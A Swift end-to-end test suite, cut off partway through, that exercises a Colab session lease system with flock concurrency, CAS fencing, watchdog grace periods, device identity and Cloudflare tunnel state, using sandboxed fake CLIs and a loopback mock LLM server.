import Darwin
import Foundation
import Testing
import HimalayaCore
@testable import HimalayaInfra

@Suite("Colab Mode A Shuttle & llama.cpp P0 E2E Tests", .serialized)
struct ColabShuttleAndLlamaE2ETests {

    // MARK: - Isolated Sandbox Helpers (Zero Real Colab / Zero Keychain)

    private func makeTempDir(_ label: String) throws -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appendingPathComponent("himalaya-shuttle-e2e-\(label)-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    private func writeExecutable(_ content: String, at url: URL) throws {
        try AtomicFileStore.writeAtomically(Data(content.utf8), to: url, permissions: 0o700)
    }

    private func python3URL() throws -> URL {
        let candidates = [
            "/opt/homebrew/bin/python3",
            "/usr/local/bin/python3",
            "/Library/Frameworks/Python.framework/Versions/Current/bin/python3",
            "/usr/bin/python3"
        ]
        for path in candidates where FileManager.default.isExecutableFile(atPath: path) {
            return URL(fileURLWithPath: path)
        }
        throw NSError(domain: "ColabShuttleAndLlamaE2ETests", code: 1, userInfo: [NSLocalizedDescriptionKey: "python3 not found"])
    }

    private func installFakeKeyringModule(in siteDir: URL) throws {
        try FileManager.default.createDirectory(at: siteDir, withIntermediateDirectories: true)
        try AtomicFileStore.writeAtomically(
            Data("""
            import json, os
            class PasswordDeleteError(Exception):
                pass
            def _load():
                p = os.environ["FAKE_KEYRING_PATH"]
                if not os.path.exists(p): return {}
                with open(p, "r", encoding="utf-8") as fh: return json.load(fh)
            def _save(d):
                with open(os.environ["FAKE_KEYRING_PATH"], "w", encoding="utf-8") as fh: json.dump(d, fh)
            def get_password(s, u): return _load().get(f"{s}::{u}")
            def set_password(s, u, v):
                d = _load(); d[f"{s}::{u}"] = v; _save(d)
            def delete_password(s, u):
                d = _load(); k = f"{s}::{u}"
                if k not in d: raise PasswordDeleteError("missing")
                del d[k]; _save(d)
            """.utf8),
            to: siteDir.appendingPathComponent("keyring.py"),
            permissions: 0o600
        )
    }

    private func writeProxyGuardColabShims(in siteDir: URL, fakeColab: URL) throws {
        let pkgDir = siteDir.appendingPathComponent("colab_cli", isDirectory: true)
        try FileManager.default.createDirectory(at: pkgDir, withIntermediateDirectories: true)
        try AtomicFileStore.writeAtomically(Data(), to: pkgDir.appendingPathComponent("__init__.py"), permissions: 0o600)
        try AtomicFileStore.writeAtomically(
            Data("""
            class Client:
                def assign(self, *args, **kwargs):
                    raise AssertionError("Client.assign must be blocked by proxy_guard")
            """.utf8),
            to: pkgDir.appendingPathComponent("client.py"),
            permissions: 0o600
        )
        try AtomicFileStore.writeAtomically(
            Data("""
            import subprocess, sys
            def main():
                res = subprocess.run(["\(fakeColab.path)"] + sys.argv[1:])
                sys.exit(res.returncode)
            """.utf8),
            to: pkgDir.appendingPathComponent("cli.py"),
            permissions: 0o600
        )
    }

    private func decodeEmbeddedSwapdScript(from launcherScript: String) -> String {
        guard let startRange = launcherScript.range(of: "base64.b64decode(\""),
              let endRange = launcherScript[startRange.upperBound...].range(of: "\")")
        else {
            return launcherScript
        }
        let b64 = String(launcherScript[startRange.upperBound..<endRange.lowerBound])
        guard let data = Data(base64Encoded: b64) else { return launcherScript }
        return String(decoding: data, as: UTF8.self)
    }

    private func filePermissionsOctal(at url: URL) throws -> Int {
        var st = stat()
        guard lstat(url.path, &st) == 0 else {
            throw NSError(domain: "ColabShuttleAndLlamaE2ETests", code: 2, userInfo: [NSLocalizedDescriptionKey: "lstat failed for \(url.path)"])
        }
        return Int(st.st_mode & 0o777)
    }

    // MARK: - 1. Eight-Process Real Python flock Concurrency, CAS Fencing & 5-in-1 Truth

    @Test("Shuttle E2E 01. 8 concurrent python3 processes flock race on owner.json, CAS fencing, offline handoff_grace_until, and 5-in-1 remote truth snapshot")
    func eightProcessConcurrentFlockLeaseClaimAndCASFencing() async throws {
        let dir = try makeTempDir("flock-race")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        let stateDir = dir.appendingPathComponent("state", isDirectory: true)
        let watchdogCfg = dir.appendingPathComponent("himalaya-watchdog.json")
        let watchdogPid = dir.appendingPathComponent("himalaya-watchdog.pid")
        let watchdogDl = dir.appendingPathComponent("himalaya-watchdog.deadline")
        let heartbeatFile = dir.appendingPathComponent("himalaya-heartbeat")
        let cfStateFile = dir.appendingPathComponent("himalaya-cloudflare.json")
        let cfPidFile = dir.appendingPathComponent("himalaya-cloudflared.pid")
        let procMountsFile = dir.appendingPathComponent("proc-mounts")
        let driveMountDir = dir.appendingPathComponent("drive", isDirectory: true)
        try FileManager.default.createDirectory(at: stateDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: driveMountDir.appendingPathComponent("MyDrive", isDirectory: true), withIntermediateDirectories: true)

        let sandboxEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "HIMALAYA_STATE_DIR": stateDir.path,
            "WATCHDOG_STATE_FILE": watchdogCfg.path,
            "HIMALAYA_WATCHDOG_PID_FILE": watchdogPid.path,
            "HIMALAYA_WATCHDOG_DEADLINE_FILE": watchdogDl.path,
            "HIMALAYA_HEARTBEAT_FILE": heartbeatFile.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": cfPidFile.path,
            "HIMALAYA_PROC_MOUNTS_PATH": procMountsFile.path,
            "HIMALAYA_DRIVE_MOUNT_POINT": driveMountDir.path,
            "PATH": "/usr/bin:/bin"
        ]

        // Static safety check: never pkill sshd across all claim modes
        for mode in ColabShuttleClaimMode.allCases {
            let script = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
                mode: mode,
                device: ColabDeviceIdentity(deviceID: "dev-0123456789ab", deviceName: "Mac \"Test\" 'A'"),
                expectedEpoch: nil,
                handoffGraceSeconds: mode == .parkOffline ? 1800 : nil
            )
            #expect(!script.lowercased().contains("pkill sshd"))
        }

        // 1. Launch 8 real concurrent python3 processes racing to claim active lease
        let results: [(idx: Int, exitCode: Int32, stdout: String, stderr: String)] = await withTaskGroup(
            of: (Int, Int32, String, String).self
        ) { group in
            for idx in 1...8 {
                let hex = String(format: "%012x", idx)
                let device = ColabDeviceIdentity(deviceID: "dev-\(hex)", deviceName: "Mac-Node-\(idx)")
                let script = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
                    mode: .claimActive,
                    device: device,
                    expectedEpoch: nil,
                    handoffGraceSeconds: nil
                )
                group.addTask {
                    let res = await AsyncProcessRunner.run(
                        executable: py,
                        arguments: ["-c", script],
                        environment: sandboxEnv,
                        timeout: .seconds(15)
                    )
                    return (idx, res.exitCode, res.stdout, res.stderr)
                }
            }
            var collected: [(Int, Int32, String, String)] = []
            for await item in group { collected.append(item) }
            return collected
        }

        #expect(results.count == 8)
        var observedEpochs: [Int] = []
        for r in results {
            #expect(r.exitCode == 0, "worker \(r.idx) failed: \(r.stderr)")
            let snap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: r.stdout), "worker \(r.idx) stdout: \(r.stdout)")
            #expect(snap.claimed == true)
            #expect(snap.fencedOut == false)
            let owner = try #require(snap.owner)
            #expect(owner.state == .active)
            #expect(owner.serverNowEpoch > 0)
            observedEpochs.append(owner.leaseEpoch)
        }
        // Strictly monotonic 1...8 with zero lost updates or duplicate epochs
        #expect(observedEpochs.sorted() == Array(1...8))

        // Verify owner.json on disk is intact JSON with epoch 8 and 0o600 permissions
        let ownerFile = stateDir.appendingPathComponent("owner.json")
        #expect(try filePermissionsOctal(at: ownerFile) == 0o600)
        let ownerRaw = try AtomicFileStore.readData(at: ownerFile)
        let ownerObj = try #require(try JSONSerialization.jsonObject(with: ownerRaw) as? [String: Any])
        let diskLeaseBeforeFence = try #require(RemoteOwnerLease.parse(fromJSONObject: ownerObj))
        #expect(diskLeaseBeforeFence.leaseEpoch == 8)

        // 2. CAS fencing: stale expected_epoch=3 MUST return claimed=false, fenced_out=true and NOT mutate owner.json
        let staleScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .claimActive,
            device: ColabDeviceIdentity(deviceID: "dev-ffffffffffff", deviceName: "Stale-Mac"),
            expectedEpoch: 3,
            handoffGraceSeconds: nil
        )
        let staleRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", staleScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(staleRes.exitCode == 0, "stderr: \(staleRes.stderr)")
        let staleSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: staleRes.stdout))
        #expect(staleSnap.claimed == false)
        #expect(staleSnap.fencedOut == true)
        #expect(staleSnap.owner?.leaseEpoch == 8)
        #expect(staleSnap.owner?.ownerDeviceID == diskLeaseBeforeFence.ownerDeviceID)
        let ownerAfterFence = try AtomicFileStore.readData(at: ownerFile)
        #expect(ownerAfterFence == ownerRaw)

        // 3. Offline park with matching expected_epoch=8 + handoff_grace_seconds=1800
        try AtomicFileStore.writeAtomically(
            Data(#"{"deadline_epoch":null,"unlimited":true,"idle_timeout_s":900,"started":1700000100.0}"#.utf8),
            to: watchdogCfg,
            permissions: 0o600
        )
        let parkScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .parkOffline,
            device: ColabDeviceIdentity(deviceID: "dev-aaaaaaaaaaaa", deviceName: "Commuter-Mac"),
            expectedEpoch: 8,
            handoffGraceSeconds: 1800
        )
        let parkRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", parkScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(parkRes.exitCode == 0, "stderr: \(parkRes.stderr)")
        let parkSnap = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: parkRes.stdout))
        #expect(parkSnap.claimed == true)
        #expect(parkSnap.fencedOut == false)
        #expect(parkSnap.owner?.leaseEpoch == 9)
        #expect(parkSnap.owner?.state == .detachedOffline)
        let graceEpoch = try #require(parkSnap.watchdog?.handoffGraceUntilEpoch)
        let parkServerNow = try #require(parkSnap.owner?.serverNowEpoch)
        #expect(graceEpoch >= parkServerNow + 1790 && graceEpoch <= parkServerNow + 1810)
        #expect(FileManager.default.fileExists(atPath: heartbeatFile.path))

        // 4. 5-in-1 Remote Truth Inspection with live local HTTP LLM stub + live PIDs + Drive + CF + swapd + auth
        let mockServerScript = """
        import http.server, json, os, sys
        port_file = sys.argv[1]
        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path == "/health":
                    body = b'{"status":"ok"}'
                elif self.path == "/v1/models":
                    body = json.dumps({"data": [{"id": "himalaya-qwen35"}]}).encode("utf-8")
                else:
                    self.send_response(404); self.end_headers(); return
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
            def log_message(self, *a): pass
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        with open(port_file, "w", encoding="utf-8") as fh:
            fh.write(f"{srv.server_address[1]}\\n")
        srv.serve_forever()
        """
        let portFile = dir.appendingPathComponent("mock-llm.port")
        let llmServerProc = Process()
        llmServerProc.executableURL = py
        llmServerProc.arguments = ["-c", mockServerScript, portFile.path]
        try llmServerProc.run()
        defer {
            if llmServerProc.isRunning { llmServerProc.terminate() }
            llmServerProc.waitUntilExit()
        }

        // Wait for loopback server port
        var boundPort: Int?
        let waitDeadline = Date().addingTimeInterval(5.0)
        while Date() < waitDeadline {
            if let raw = try? String(contentsOf: portFile, encoding: .utf8).trimmingCharacters(in: .whitespacesAndNewlines),
               let p = Int(raw), p > 0 {
                boundPort = p; break
            }
            try await Task.sleep(for: .milliseconds(50))
        }
        let llmPort = try #require(boundPort)
        let livePID = Int(llmServerProc.processIdentifier)

        // Seed all 5+ remote truth artifacts using live PIDs
        let workloadPayload: [String: Any] = [
            "epoch": 5,
            "phase": "ready",
            "stage": "healthChecking",
            "progress": 1.0,
            "measured_vram_gb": 22.5,
            "model_id": "qwen35-27b",
            "display_name": "Qwen3.5-27B",
            "quant_pref": "Q4_K_M",
            "measured_tok_per_sec": 74.5,
            "actual_context_window": 32768,
            "mmproj_file": "mmproj-F16.gguf",
            "vm_boot_at_epoch": 1_700_000_000.0,
            "billing_started_at_epoch": 1_700_000_100.0,
            "serving": [
                "recipe": "llm",
                "repo": "Qwen/Qwen3.5-27B-GGUF",
                "quant": "Q4_K_M",
                "alias": "himalaya-qwen35",
                "pid": livePID,
                "port": llmPort,
                "measured_vram_gb": 22.5,
                "context_window": 32768
            ]
        ]
        try AtomicFileStore.writeAtomically(
            try JSONSerialization.data(withJSONObject: workloadPayload),
            to: stateDir.appendingPathComponent("workload.json"),
            permissions: 0o600
        )
        try AtomicFileStore.writeAtomically(Data("\(livePID)\n".utf8), to: watchdogPid, permissions: 0o600)
        try AtomicFileStore.writeAtomically(Data("\(livePID)\n".utf8), to: stateDir.appendingPathComponent("swapd.pid"), permissions: 0o600)
        try AtomicFileStore.writeAtomically(
            Data("drive \(driveMountDir.path) fuse.drive rw 0 0\n".utf8),
            to: procMountsFile,
            permissions: 0o600
        )
        // Legacy remote cloudflare.json containing `"is_named"` must decode cleanly without throwing
        try AtomicFileStore.writeAtomically(
            Data(#"{"pid":\#(livePID),"public_url":"https://shuttle-demo.trycloudflare.com","is_named":true,"updated_at":1700000200.0,"expires_at_epoch":null}"#.utf8),
            to: cfStateFile,
            permissions: 0o600
        )
        try AtomicFileStore.writeAtomically(
            Data(#"{"requires_api_key":true,"bearer_token":"sk-shuttle-test"}"#.utf8),
            to: stateDir.appendingPathComponent("auth.json"),
            permissions: 0o600
        )

        let inspectScript = ColabPythonBridgeScripts.remoteShuttleClaimOrInspectScript(
            mode: .inspectOnly,
            device: ColabDeviceIdentity(deviceID: "dev-bbbbbbbbbbbb", deviceName: "Mac-B"),
            expectedEpoch: nil,
            handoffGraceSeconds: nil
        )
        let inspectRes = await AsyncProcessRunner.run(executable: py, arguments: ["-c", inspectScript], environment: sandboxEnv, timeout: .seconds(10))
        #expect(inspectRes.exitCode == 0, "stderr: \(inspectRes.stderr)")
        let truth = try #require(ColabCLIRunner.parseRemoteShuttleTruthSnapshot(stdout: inspectRes.stdout))
        #expect(truth.claimed == false)
        #expect(truth.fencedOut == false)
        #expect(truth.owner?.leaseEpoch == 9)
        #expect(truth.workload?.isProcessAlive == true)
        #expect(truth.workload?.isHealthy == true)
        #expect(truth.workload?.modelID == "qwen35-27b")
        #expect(truth.workload?.displayName == "Qwen3.5-27B")
        #expect(truth.workload?.quantPref == "Q4_K_M")
        #expect(truth.workload?.measuredTokPerSec == 74.5)
        #expect(truth.workload?.actualContextWindow == 32768)
        #expect(truth.workload?.mmprojFile == "mmproj-F16.gguf")
        #expect(truth.watchdog?.alive == true)
        #expect(truth.watchdog?.unlimited == true)
        #expect(truth.watchdog?.idleTimeoutSeconds == 900)
        #expect(truth.watchdog?.handoffGraceUntilEpoch != nil)
        #expect(truth.drive?.isVerifiedMounted == true)
        #expect(truth.cloudflare?.active == true)
        #expect(truth.cloudflare?.publicURL == "https://shuttle-demo.trycloudflare.com")
        #expect(truth.swapd?.isAlive == true)
        #expect(truth.swapd?.pid == livePID)
        #expect(truth.auth?.requiresAPIKey == true)
        #expect(truth.auth?.bearerToken == "sk-shuttle-test")
        #expect(truth.vmBootAtEpoch == 1_700_000_000.0)
        #expect(truth.billingStartedAtEpoch == 1_700_000_100.0)
    }

    // MARK: - 2. Anti-Clone Device Identity Provider

    @Test("Shuttle E2E 02. Anti-clone device_id binds IOPlatformUUID + appSupportRootPath and degrades safely when UUID is unavailable")
    func antiCloneDeviceIdentityProviderAndLiveService() throws {
        let dirA = try makeTempDir("dev-a")
        let dirB = try makeTempDir("dev-b")
        defer {
            try? FileManager.default.removeItem(at: dirA)
            try? FileManager.default.removeItem(at: dirB)
        }

        let pathsA = AppSupportPaths(rootURL: dirA)
        let pathsB = AppSupportPaths(rootURL: dirB)

        // Same Mac, two distinct TempDirs -> distinct valid dev-<12hex> IDs
        let idA = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsA)
        let idB = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsB)
        #expect(ColabDeviceIdentity.isValidDeviceID(idA.deviceID))
        #expect(ColabDeviceIdentity.isValidDeviceID(idB.deviceID))
        #expect(idA.deviceID != idB.deviceID)
        #expect(idA.deviceID == ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsA).deviceID)

        // Same path, different platform UUID (VM/Time-Machine clone) -> distinct IDs
        let clone1 = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsA, platformUUIDOverride: "UUID-HOST-1", deviceNameOverride: "Mac-1")
        let clone2 = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsA, platformUUIDOverride: "UUID-HOST-2", deviceNameOverride: "Mac-2")
        #expect(ColabDeviceIdentity.isValidDeviceID(clone1.deviceID))
        #expect(ColabDeviceIdentity.isValidDeviceID(clone2.deviceID))
        #expect(clone1.deviceID != clone2.deviceID)

        // Sandbox degraded UUID ("") still strongly bound to appSupportRootPath
        let degradedA = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsA, platformUUIDOverride: "")
        let degradedB = ColabDeviceIdentityProvider.resolve(appSupportPaths: pathsB, platformUUIDOverride: "")
        #expect(ColabDeviceIdentity.isValidDeviceID(degradedA.deviceID))
        #expect(ColabDeviceIdentity.isValidDeviceID(degradedB.deviceID))
        #expect(degradedA.deviceID != degradedB.deviceID)

        // LiveComputeBackendService returns matching device identity without touching Keychain
        let serviceA = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: nil,
            appSupportPaths: pathsA,
            homeDirectoryURL: dirA
        )
        let serviceB = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: nil,
            appSupportPaths: pathsB,
            homeDirectoryURL: dirB
        )
        #expect(serviceA.localDeviceIdentity().deviceID == idA.deviceID)
        #expect(serviceB.localDeviceIdentity().deviceID == idB.deviceID)
        #expect(serviceA.localDeviceIdentity().deviceID != serviceB.localDeviceIdentity().deviceID)
    }

    // MARK: - 3. Heartbeat Refresh + Owner Takeover Detection + Retain Session Binding + Cloudflare + Region

    @Test("Shuttle E2E 03. Guarded heartbeat touches heartbeat file & detects B-machine takeover, retainLocalSessionBinding preserves kernel_id, Cloudflare persists/cleans 0o600 JSON, and region parses")
    func heartbeatOwnerCheckRetainBindingCloudflareAndRegion() async throws {
        let dir = try makeTempDir("live-shuttle")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        let binDir = dir.appendingPathComponent("bin", isDirectory: true)
        let homeDir = dir.appendingPathComponent("home", isDirectory: true)
        let siteDir = dir.appendingPathComponent("site", isDirectory: true)
        let appSupportDir = dir.appendingPathComponent("app-support", isDirectory: true)
        let stateDir = dir.appendingPathComponent("remote-state", isDirectory: true)
        let keyringFile = dir.appendingPathComponent("keyring.json")
        let heartbeatFile = dir.appendingPathComponent("himalaya-heartbeat")
        let cfStateFile = dir.appendingPathComponent("himalaya-cloudflare.json")
        let cfPidFile = dir.appendingPathComponent("himalaya-cloudflared.pid")
        let cfLogFile = dir.appendingPathComponent("himalaya-cloudflared.log")
        try FileManager.default.createDirectory(at: binDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: homeDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: siteDir, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: stateDir, withIntermediateDirectories: true)

        try installFakeKeyringModule(in: siteDir)
        let tokenJSON = #"{"token":"acc-shuttle","refresh_token":"rt-shuttle","client_id":"cid"}"#
        try AtomicFileStore.writeAtomically(
            try JSONEncoder().encode([
                "google-colab-cli::oauth_token": tokenJSON,
                "dev.himalaya.colab.slot::acct-shuttle": tokenJSON
            ]),
            to: keyringFile,
            permissions: 0o600
        )

        // Fake cloudflared binary that prints a trycloudflare URL and stays alive until SIGTERM
        let fakeCloudflared = binDir.appendingPathComponent("cloudflared")
        try writeExecutable(
            """
            #!\(py.path)
            import signal, sys, time
            signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
            print("INF | https://shuttle-live-test.trycloudflare.com", flush=True)
            print("INF Registered tunnel connection connIndex=0 connection=fake-01 location=sjc01 protocol=quic", flush=True)
            while True:
                time.sleep(0.2)
            """,
            at: fakeCloudflared
        )

        // Fake colab CLI: executes stdin python script directly inside sandbox env for `exec`, serves JSON for `sessions` & `new`
        let fakeColab = binDir.appendingPathComponent("colab")
        try writeExecutable(
            """
            #!\(py.path)
            import json, os, subprocess, sys
            args = sys.argv[1:]
            if "whoami" in args:
                print("shuttle-e2e@example.com")
                sys.exit(0)
            if "sessions" in args:
                print(json.dumps({"sessions": [{
                    "name": "sess-shuttle",
                    "endpoint": "m-s-shuttle-west1",
                    "accelerator": "L4",
                    "high_mem": False,
                    "runtime_proxy_url": "https://8080-m-s-shuttle-west1.us-west1.prod.r.colab.dev"
                }]}))
                sys.exit(0)
            if "new" in args:
                print(json.dumps({
                    "endpoint": "m-s-shuttle-asia1",
                    "runtime_proxy_url": "https://8080-m-s-shuttle-asia1.asia-northeast1.prod.r.colab.dev"
                }))
                sys.exit(0)
            if "exec" in args:
                code = sys.stdin.read()
                res = subprocess.run([sys.executable, "-c", code], env=dict(os.environ))
                sys.exit(res.returncode)
            sys.exit(2)
            """,
            at: fakeColab
        )
        try writeProxyGuardColabShims(in: siteDir, fakeColab: fakeColab)

        let paths = AppSupportPaths(rootURL: appSupportDir)
        try paths.ensureBaseDirectories()
        let baseEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "PATH": "\(binDir.path):/usr/bin:/bin",
            "PYTHONPATH": siteDir.path,
            "FAKE_KEYRING_PATH": keyringFile.path,
            "HIMALAYA_STATE_DIR": stateDir.path,
            "HIMALAYA_HEARTBEAT_FILE": heartbeatFile.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": cfPidFile.path,
            "HIMALAYA_CLOUDFLARE_LOG_FILE": cfLogFile.path
        ]
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: AppLogCenter(capacity: 64),
            appSupportPaths: paths,
            homeDirectoryURL: homeDir,
            baseEnvironmentProvider: { baseEnv },
            customColabPath: fakeColab.path
        )
        let acct = try #require(try await service.adoptActiveKeyringAccount())

        // 1. Heartbeat without owner.json -> touches heartbeat file, returns nil
        let initialLease = try await service.sendKernelHeartbeatCheckingOwner(accountID: acct.id, sessionName: "sess-shuttle")
        #expect(initialLease == nil)
        #expect(FileManager.default.fileExists(atPath: heartbeatFile.path))

        // 2. Machine B claims active lease via LiveComputeBackendService.claimOrInspectRemoteShuttle
        let deviceB = ColabDeviceIdentity(deviceID: "dev-bbbbbbbbbbbb", deviceName: "Studio-Mac-B")
        let claimedSnap = try await service.claimOrInspectRemoteShuttle(
            accountID: acct.id,
            sessionName: "sess-shuttle",
            mode: .claimActive,
            device: deviceB,
            expectedEpoch: nil,
            handoffGraceSeconds: nil
        )
        #expect(claimedSnap.claimed == true)
        #expect(claimedSnap.owner?.leaseEpoch == 1)
        #expect(claimedSnap.owner?.ownerDeviceID == "dev-bbbbbbbbbbbb")

        // 3. Machine A's next heartbeat immediately observes Machine B's takeover lease
        let detectedLease = try #require(try await service.sendKernelHeartbeatCheckingOwner(accountID: acct.id, sessionName: "sess-shuttle"))
        #expect(detectedLease.ownerDeviceID == "dev-bbbbbbbbbbbb")
        #expect(detectedLease.ownerDeviceName == "Studio-Mac-B")
        #expect(detectedLease.leaseEpoch == 1)
        #expect(detectedLease.state == .active)

        // 4. retainLocalSessionBinding preserves colab-state.json entry + kernel_id (zero kernel leak)
        let stateFileURL = try await service.slotCoordinator.ensureAccountExistsAndStateFileURL(accountID: acct.id)
        let seededState: [String: Any] = [
            "sess-shuttle": [
                "name": "sess-shuttle",
                "endpoint": "m-s-shuttle-west1",
                "kernel_id": "kern-preserve-001",
                "session_id": "jsess-preserve-002",
                "token": "tok-abc",
                "url": "https://8080-m-s-shuttle-west1.us-west1.prod.r.colab.dev"
            ]
        ]
        try AtomicFileStore.writeAtomically(
            try JSONSerialization.data(withJSONObject: seededState, options: [.prettyPrinted, .sortedKeys]),
            to: stateFileURL,
            permissions: 0o600
        )
        await service.retainLocalSessionBinding(accountID: acct.id, sessionName: "sess-shuttle", endpoint: "m-s-shuttle-west1")
        let preservedRaw = try AtomicFileStore.readData(at: stateFileURL)
        let preservedRoot = try #require(try JSONSerialization.jsonObject(with: preservedRaw) as? [String: Any])
        let preservedEntry = try #require(preservedRoot["sess-shuttle"] as? [String: Any])
        #expect(preservedEntry["endpoint"] as? String == "m-s-shuttle-west1")
        #expect(preservedEntry["kernel_id"] as? String == "kern-preserve-001")
        #expect(preservedEntry["session_id"] as? String == "jsess-preserve-002")

        // 5. Cloudflare exposure persists 0o600 JSON state file and closeCloudflareExposure cleans it up
        let cfHandle = try await service.openCloudflareExposure(
            accountID: acct.id,
            sessionName: "sess-shuttle",
            remotePort: 8000,
            exposureMinutes: ComputeGuardsConfig.sessionLifetimeCloudflareMinutes
        )
        #expect(cfHandle.publicURL.absoluteString == "https://shuttle-live-test.trycloudflare.com")
        #expect(FileManager.default.fileExists(atPath: cfStateFile.path))
        #expect(try filePermissionsOctal(at: cfStateFile) == 0o600)
        let cfData = try AtomicFileStore.readData(at: cfStateFile)
        let cfObj = try #require(try JSONSerialization.jsonObject(with: cfData) as? [String: Any])
        #expect(cfObj["public_url"] as? String == "https://shuttle-live-test.trycloudflare.com")
        #expect((cfObj["pid"] as? NSNumber)?.intValue ?? 0 > 1)
        #expect(cfObj["is_named"] == nil)
        #expect(cfObj["updated_at"] != nil)

        await service.closeCloudflareExposure(accountID: acct.id, sessionName: "sess-shuttle")
        #expect(!FileManager.default.fileExists(atPath: cfStateFile.path))
        #expect(!FileManager.default.fileExists(atPath: cfPidFile.path))

        // 6. listServerSessions & allocateSession populate runtimeRegion from runtime_proxy_url
        let listed = try await service.listServerSessions(accountID: acct.id)
        #expect(listed.count == 1)
        #expect(listed.first?.runtimeRegion == ColabRuntimeRegion(code: "us-west1", country: .unitedStates))

        let allocated = try await service.allocateSession(
            request: ComputeAllocationRequest(
                accountID: acct.id,
                sessionName: "sess-asia",
                accelerator: .t4,
                requestHighMem: false,
                require80GB: false,
                requiresBlockingVRAMProbe: false
            )
        )
        #expect(allocated.endpoint == "m-s-shuttle-asia1")
        #expect(allocated.runtimeRegion == ColabRuntimeRegion(code: "asia-northeast1", country: .japan))

        await service.shutdownLocalSubprocessesOnly()
    }

    // MARK: - 4. Watchdog handoff_grace_until & Unlimited Preservation

    @Test("Shuttle E2E 04. Watchdog preserves unlimited across preserveWatchdogDeadline=True and pauses idle shutdown during handoff_grace_until")
    func watchdogHandoffGraceAndUnlimitedPreservation() async throws {
        let dir = try makeTempDir("watchdog-p04")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        var cfg = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg.localPort = 8000
        let swapdSrc = ColabCLIRunner.buildRemoteWorkloadScript(
            prelude: "_himalaya_env = {}",
            config: cfg,
            maxRunMinutes: 60, // Machine B has local 60m cap, MUST NOT clobber remote unlimited!
            measuredVRAMGB: 24.0,
            preserveWatchdogDeadline: true
        )
        let scriptFile = dir.appendingPathComponent("swapd.py")
        try AtomicFileStore.writeAtomically(Data(swapdSrc.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, http.server, json, os, re, shutil, signal, socket, subprocess, sys, textwrap, threading, time, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        work_dir = sys.argv[2]
        tree = ast.parse(src, filename="<swapd>")
        compile(tree, "<swapd>", "exec")

        def load_watchdog_ns(sub_dir, preserve_flag, max_run_s):
            os.makedirs(sub_dir, exist_ok=True)
            ns = {
                "json": json, "os": os, "re": re, "shutil": shutil, "signal": signal,
                "socket": socket, "subprocess": subprocess, "sys": sys, "textwrap": textwrap,
                "threading": threading, "time": time, "urllib": urllib,
                "PROC_ROOT": "/proc", "STOP_WAIT_TIMEOUT_S": 3.0, "GPU_MEM_RELEASED_MIB": 1500.0,
                "_LAST_STAGE": "installingWatchdog", "_LAST_FRACTION": 0.0, "_LAST_DL_GB": None, "_LAST_TOTAL_GB": None,
                "_MY_EPOCH": 0, "_SWAP_MANAGED_MODE": False, "_EMIT_LOCK": threading.Lock(), "_OLD_SERVER_STOPPED": False,
                "WATCHDOG_PID_FILE": os.path.join(sub_dir, "wd.pid"),
                "WATCHDOG_CFG_FILE": os.path.join(sub_dir, "wd.json"),
                "WATCHDOG_DEADLINE_FILE": os.path.join(sub_dir, "wd.deadline"),
                "WATCHDOG_SCRIPT_FILE": os.path.join(sub_dir, "wd.py"),
                "WATCHDOG_LOG_FILE": os.path.join(sub_dir, "wd.log"),
                "HEARTBEAT_FILE": os.path.join(sub_dir, "hb"),
                "WORKLOAD_READY_FILE": os.path.join(sub_dir, "ready"),
                "IDLE_TIMEOUT_S": 1800,
                "MAX_RUN_SECONDS": max_run_s,
                "PRESERVE_WATCHDOG_DEADLINE": preserve_flag,
            }
            wanted = {
                "_emit", "_touch_heartbeat", "_remove_workload_ready_file", "_read_pid_file",
                "_is_pid_alive", "_is_pgroup_alive", "_read_proc_starttime", "_read_proc_pgid",
                "_query_gpu_memory_used_mib", "_can_bind_loopback_port", "_stop_process_group_verified",
                "_read_existing_watchdog_deadline", "_stop_pid_file", "_discover_runtime_addr", "_install_watchdog"
            }
            for node in tree.body:
